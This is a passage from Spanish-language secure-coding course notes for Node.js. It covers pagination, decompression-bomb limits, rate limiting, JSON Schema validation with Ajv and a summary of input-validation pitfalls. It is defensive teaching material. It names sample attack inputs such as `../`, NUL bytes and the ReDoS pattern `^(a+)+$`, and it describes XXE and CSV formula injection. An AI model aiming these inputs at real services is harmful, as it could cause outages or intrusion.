| **CPU** | Una entrada provoca **mucho cálculo** | **ReDoS** (visto antes), o pedir un hash lento miles de veces | Regex seguras, límite de longitud, rate limiting en el login |
| **Almacenamiento / memoria** | Un archivo comprimido se **expande enormemente** al descomprimirlo | **Bomba de descompresión** (ver abajo) | `zlib` con `maxOutputLength` |
| **Límites de concurrencia** | Una entrada **ralentiza** un hilo o proceso hasta llegar al máximo de hilos, procesos o **conexiones a la base de datos** | Consultas lentas que ocupan todo el pool de conexiones | Timeouts en peticiones y consultas (`maxTimeMS` en MongoDB) |

### Autenticación primero

Estos riesgos se reducen con **autenticación**, porque el atacante tiene que **revelar algo sobre sí mismo**. En general:

1. **Elimina primero** los riesgos de amplificación **sin autenticar**.
2. Para el resto, considera **exigir autenticación**.

### Paginación

Una solución parcial al consumo de ancho de banda: en vez de devolver un resultado enorme, devolver **resultados pequeños** cada vez. Así el atacante tiene que hacer **muchas peticiones**.

```js
// Paginación con un máximo que el cliente NO puede superar
app.get('/polizas', authenticate, async (req, res) => {
  const limite = Math.min(parseEnteroEnRango(req.query.limit ?? '20', 1, 100) ?? 20, 100);
  const pagina = parseEnteroEnRango(req.query.page ?? '1', 1, 10_000) ?? 1;

  const polizas = await Poliza.find({ tomadorId: req.user.id })
    .skip((pagina - 1) * limite)
    .limit(limite)
    .maxTimeMS(2000);                          // la consulta no puede ocupar una conexión más de 2 s

  res.json({ pagina, limite, polizas });
});
```

### Bombas de descompresión (probado)

Un archivo pequeño puede expandirse enormemente. En la prueba, **100 MB de ceros** quedaron en **99,6 KB** comprimidos: un factor de **más de 1000x**. Sin límite, ese archivo se traga 100 MB de memoria; con miles de peticiones, el servidor cae.

```js
const zlib = require('node:zlib');

// ✅ Límite de salida al descomprimir
zlib.gunzipSync(archivoSubido, { maxOutputLength: 10 * 1024 * 1024 });   // máx. 10 MB
// Con la bomba de prueba: lanza ERR_BUFFER_TOO_LARGE en vez de reservar 100 MB
```

### Repartir la carga

Si no se pueden eliminar las entradas con mucha amplificación, **reparte la carga**. Por ejemplo, para distribuir **archivos grandes**, usa una **CDN** (*Content Delivery Network*), torrent o algo similar. Muchas webs usan CDN para que peticiones simples con respuestas grandes **no saturen sus servidores** (en Azure: Azure Front Door o Azure CDN delante de Blob Storage).

> Combina medidas pequeñas como **autenticación, paginación y distribución**: juntas hacen que los ataques a gran escala sean **mucho menos eficaces**.

### Rate limiting

Una medida **sencilla y muy usada** para mejorar la disponibilidad es el **rate limiting**: limitar la **frecuencia de las peticiones**, por ejemplo por **usuario**, **clave de API** o **dirección IP**.

| Ventaja | Detalle |
| --- | --- |
| **No molesta al uso normal** | Siempre que los límites sean **relativamente altos** |
| **Frena los DoS desde un solo equipo** | Los hace **mucho menos eficaces** |
| **Ayuda algo contra los DDoS** | Reduce lo que puede hacer **cada** equipo atacante |
| **Evita problemas accidentales** | Por ejemplo, un cliente con un bucle que reintenta sin parar |

> 💡 Combinado con la **paginación**, funciona mejor: si obligas al atacante a hacer **muchas peticiones pequeñas**, es más probable que **choque con el límite**.

```js
// En la aplicación: express-rate-limit
const { rateLimit } = require('express-rate-limit');

app.use('/api', rateLimit({
  windowMs: 60_000,          // ventana de 1 minuto
  limit: 300,                // 300 peticiones por minuto y cliente: alto para el uso normal
  standardHeaders: 'draft-7',
  legacyHeaders: false,
}));

// Más estricto en el login, que es caro (hash lento) y atractivo para fuerza bruta
app.use('/auth/login', rateLimit({ windowMs: 15 * 60_000, limit: 10 }));
```

> **Ojo en AKS:** por defecto el contador vive **en la memoria de cada pod**. Con 5 réplicas, el límite real es **5 veces** el configurado. Para un límite global, usa un **almacén compartido**, como **Redis** (por ejemplo, con el paquete `rate-limit-redis`).

```xml
<!-- Delante de la API: Azure API Management, límite por IP -->
<inbound>
  <rate-limit-by-key calls="300" renewal-period="60"
                     counter-key="@(context.Request.IpAddress)" />
</inbound>
```

> Limitar en la **puerta de entrada** (APIM, Front Door, el ingress de Kubernetes) frena el tráfico **antes** de que llegue a tus pods. Limitar **en la aplicación** permite reglas finas por **usuario** o por **ruta**. Lo ideal es **combinar ambas**.

> El rate limiting **no es una solución completa**, pero es una forma **fácil y barata** de **aumentar el costo y el esfuerzo** del atacante.

## Validar formatos de datos: JSON

### Por qué JSON es seguro por defecto

JSON **no tiene** la capacidad incorporada de declarar **entidades externas** ni **expresiones** que muchas herramientas intentarían ejecutar (algo que sí tienen otros formatos, como XML). Desde el punto de vista de la seguridad, eso es una **ventaja**.

Además, hay herramientas que **validan la sintaxis** de JSON fácilmente, muchas veces como parte de convertirlo a un formato interno útil (por ejemplo, `JSON.parse` o el middleware `express.json()`).

### Ir más allá: JSON Schema

Que un JSON tenga **sintaxis válida** no significa que tenga **los datos correctos**. Con **JSON Schema** puedes definir con precisión el **formato esperado** de los datos, y un validador comprueba que lo que llega **cumple esa estructura**:

- **Campos obligatorios**
- **Tipos de datos**
- **Restricciones de valores** (longitudes, rangos, patrones, valores permitidos)

> JSON es simple y seguro por defecto, pero **no te saltes la validación**: usa JSON Schema para imponer las reglas.

### Ejemplo en Express con Ajv

```js
const Ajv = require('ajv');
const addFormats = require('ajv-formats');

const ajv = new Ajv({ allErrors: true });
addFormats(ajv);

const cotizacionSchema = {
  type: 'object',
  required: ['placa', 'anioModelo', 'email'],
  additionalProperties: false,              // rechaza campos no esperados (evita mass assignment)
  properties: {
    placa:      { type: 'string', pattern: '^[A-Z]{3}[0-9]{3}$' },
    anioModelo: { type: 'integer', minimum: 1980, maximum: 2027 },
    email:      { type: 'string', format: 'email', maxLength: 254 },
    uso:        { type: 'string', enum: ['particular', 'publico'] },
  },
};

const validarCotizacion = ajv.compile(cotizacionSchema);

app.post('/cotizaciones', express.json({ limit: '10kb' }), (req, res) => {
  if (!validarCotizacion(req.body)) {
    return res.status(400).json({ errores: validarCotizacion.errors });
  }
  // aquí req.body ya cumple el esquema
});
```

| Regla del esquema | Qué evita |
| --- | --- |
| `required` | Peticiones incompletas |
| `type` | Que llegue un objeto o un array donde esperabas un número o un texto |
| `pattern`, `minimum`, `maximum`, `maxLength` | Valores fuera de rango o con formato inválido |
| `enum` | Valores que no están en la lista de permitidos |
| `additionalProperties: false` | Campos extra que no deberían aceptarse, como `isAdmin: true` |
| `express.json({ limit })` | Cuerpos gigantes que consuman memoria |

## Ideas clave

- JSON **no permite entidades externas ni expresiones ejecutables**: es seguro por defecto.
- Sintaxis válida ≠ datos válidos: usa **JSON Schema** para exigir campos, tipos y restricciones de valores.
- En Node, valida con **Ajv** (o el esquema de tu framework) y usa `additionalProperties: false` para rechazar campos inesperados.
- **Allowlist, no denylist**: define qué es legal (lo más estrecho razonable) y rechaza todo lo demás. Si olvidas un caso, el fallo es seguro. **CWE-20**.
- **Ataca tu propia allowlist**: prueba con valores ilegales típicos (vacío, `../`, metacaracteres, NUL, salto de línea, entradas enormes) y deja algunos como **tests automáticos**. Los **fuzzers** ayudan, pero no garantizan nada.
- **Números**: comprueba el rango **después** de convertir, exige enteros cuando corresponda y evita la coma flotante. En JavaScript, cuidado con `Number("") === 0`, `parseInt("12abc") === 12`, `NaN` y los enteros mayores que `MAX_SAFE_INTEGER`.
- Si existe una **librería de validación de confianza** (emails, HTML…), úsala y **configúrala lo más estrecha posible** (por ejemplo, solo `<b>`, `<i>`, `<a href>`). En estructuras compuestas (JSON, XML, CSV), **extrae con una librería y valida cada parte**.
- **Unicode** asigna un **punto de código** a cada carácter (21 bits). En JavaScript las cadenas son UTF-16: `'😀'.length === 2`, así que `length` y `slice` no cuentan caracteres reales.
- Usa **UTF-8** y valida que los bytes sean **válidos para la codificación** (en Node, `TextDecoder` con `fatal: true`).
- El **locale** cambia la **ordenación**, qué es una **letra** (`A-Za-z` no incluye la ñ) y las **mayúsculas/minúsculas**. Caso clásico: la **i turca** (`'I'.toLocaleLowerCase('tr') === 'ı'`). Para comparar ignorando mayúsculas, **indica el locale** explícitamente.
- Textos que **se ven iguales** pueden ser cadenas distintas (`n` + tilde vs `ñ`). **Normaliza** (NFC, NFD, NFKC o NFKD) y usa **siempre la misma forma** antes de comparar o guardar.
- **Suplantación visual**: cadenas distintas que se ven iguales (`paypa1`, `а` cirílica, ómicron griega, marcas bidireccionales). La normalización no lo resuelve todo; para identificadores críticos, usa una **allowlist estrecha** y detecta la mezcla de alfabetos y los caracteres bidi.
- **Validar texto**, como mínimo: **UTF-8 válido** + **longitud** dentro de límites. Los **nombres** de personas son difíciles: no seas demasiado estricto. Para listas cortas, usa un **conjunto de valores permitidos**; para el resto, **expresiones regulares**.
- **Regex básicas**: letras y dígitos literales, `[...]` conjuntos, `.` cualquier carácter, `*` 0 o más, `+` 1 o más, `?` 0 o 1, `( )` grupos. Por defecto **buscan en cualquier parte**: para validar hay que **anclar** con `^` y `$`.
- **Anclas**: para validar, el patrón debe empezar con `^` y terminar con `$`, para que coincida **toda** la entrada. En JavaScript, **sin la bandera `m`** (con `m` valen por línea) y sin `\A`/`\z` (no existen en JS).
- **Las regex varían entre lenguajes** (BRE, ERE, PCRE): anclas, `.` y saltos de línea, Unicode, NUL y mayúsculas. JavaScript: `^...$`; Python: `^...\Z`; Ruby: `\A...\z`. **Revisa la documentación** de tu motor.
- **Alternativas**: `^aa|bb$` significa "empieza por aa **o** termina en bb". Para validar, agrupa siempre: `^(aa|bb)$`.
- **Pruebas negativas**: incluye en los tests automáticos entradas que **deben rechazarse**. Detectan anclas y paréntesis que faltan.
- **ReDoS**: algunas regex tardan un tiempo **exponencial** con entradas maliciosas (por ejemplo, `^(a+)+$`). Los motores **NFA** (como el de JavaScript) son vulnerables; los **DFA** no. En Node, una regex lenta **bloquea todo el servidor**. Limita la longitud **antes** de aplicar la regex.
- **Evitar ReDoS**: reescribir el patrón sin cuantificadores anidados, **limitar la longitud** antes, motor DFA (`re2`), **timeout** (en Node, con `vm`) y no ejecutar regex de atacantes. ReDoS solo es real si procesa **entrada no confiable**.
- **Deserialización insegura**: lo más seguro es no aceptar objetos serializados de fuentes no confiables. Si hace falta: **formatos sin ejecución de código** (JSON) + **autenticar antes de deserializar** (firma, HMAC) + **validar**. Cuidado con la **prototype pollution** en JavaScript. **CWE-502**.
- **XML**: verifica como mínimo que esté **bien formado**, y si puedes, que sea **válido** según un esquema que **elijas tú**. Desactiva las **entidades externas (XXE)**, que permiten leer archivos y hacer SSRF, y compruébalo en los tests. JSON no tiene este problema. **CWE-611**.
- **CSV**: Excel y LibreOffice **ejecutan** las celdas que empiezan por `=`, `+`, `-` o `@` (inyección de fórmulas). Valida **cada columna según su tipo** al leer, y **neutraliza** (prefijo `'`) al exportar. **CWE-1236**.
- **Subidas de archivos**: allowlist de tipos y extensiones, nombres solo alfanuméricos (nada de `/` ni `\`), y comprobar el **contenido real** (bytes mágicos), no solo la extensión o el MIME declarado. Genera tú el nombre y guarda fuera de la carpeta pública. **CWE-434**.
- **Superficie de ataque** = que el atacante no pueda llegar a la mayoría de las interfaces. **Autoriza cada petición**, temprano y de forma que no se pueda saltar (controlador **y** modelo). **CWE-862/863**, **OWASP A01**.
- **I&A**: usa servicios reconocidos, valida la identidad antes de usarla, responde siempre **"login fallido"** sin revelar si el usuario existe (ni por el mensaje ni por el tiempo), soporta **MFA**, permite **gestores de contraseñas**, pide la contraseña actual al cambiarla y **avisa** de los cambios. **CWE-287/306**.
- Las herramientas detectan mal los fallos de autorización: **prueba que todas las rutas rechacen lo no autorizado** y mantén la implementación **revisable**. **Target (2013)**: entraron con credenciales de un proveedor y llegaron lejos por una **segmentación débil**.
- **Rutas de búsqueda** (`PATH`, `NODE_PATH`…): que el atacante no pueda controlarlas; detecta al arrancar entradas **vacías** o `.`; al concatenar, **solo añade el separador si ya hay texto**; usa **rutas completas** al ejecutar programas. **CWE-427**.
- **Variables de entorno**: en programas **setuid/setgid** pueden venir del atacante. Mejor no escribirlos; si hace falta, **borra todo el entorno** y fija solo una **allowlist**. En Node, al lanzar procesos hijos, pasa un `env` mínimo (cuidado con `NODE_OPTIONS`). **CWE-426**.
- **Arranque seguro**: seguro por defecto (sin configuración, **denegar**), **ejemplos seguros** (la gente copia y pega), configuración solo de **fuentes confiables**, y **comprobaciones al arrancar** (secretos presentes, permisos de archivos, HTTPS) que **detienen** la aplicación si fallan.
- Si hay que **desactivar una medida de seguridad**: que sea excepcional, **avisa, documenta y registra** al arrancar cómo reactivarla. Confía solo en **fuentes de configuración** confiables, y no confíes en el *secure boot* de un dispositivo que controla físicamente el atacante. **OWASP A02 (2025)**, **CWE-276**.
- **Disponibilidad**: es gestión de riesgos. Busca entradas con **apalancamiento alto** (poca entrada, muchos recursos): ancho de banda, CPU, almacenamiento y concurrencia. Mitiga con **autenticación**, **paginación con máximo**, **límites de descompresión** y **CDN**.
- **Rate limiting**: limita las peticiones por usuario, clave de API o IP. Es barato, no molesta al uso normal si los límites son altos y encarece el ataque. Con varias réplicas, usa un **contador compartido** (Redis), y combínalo con límites en la entrada (APIM).
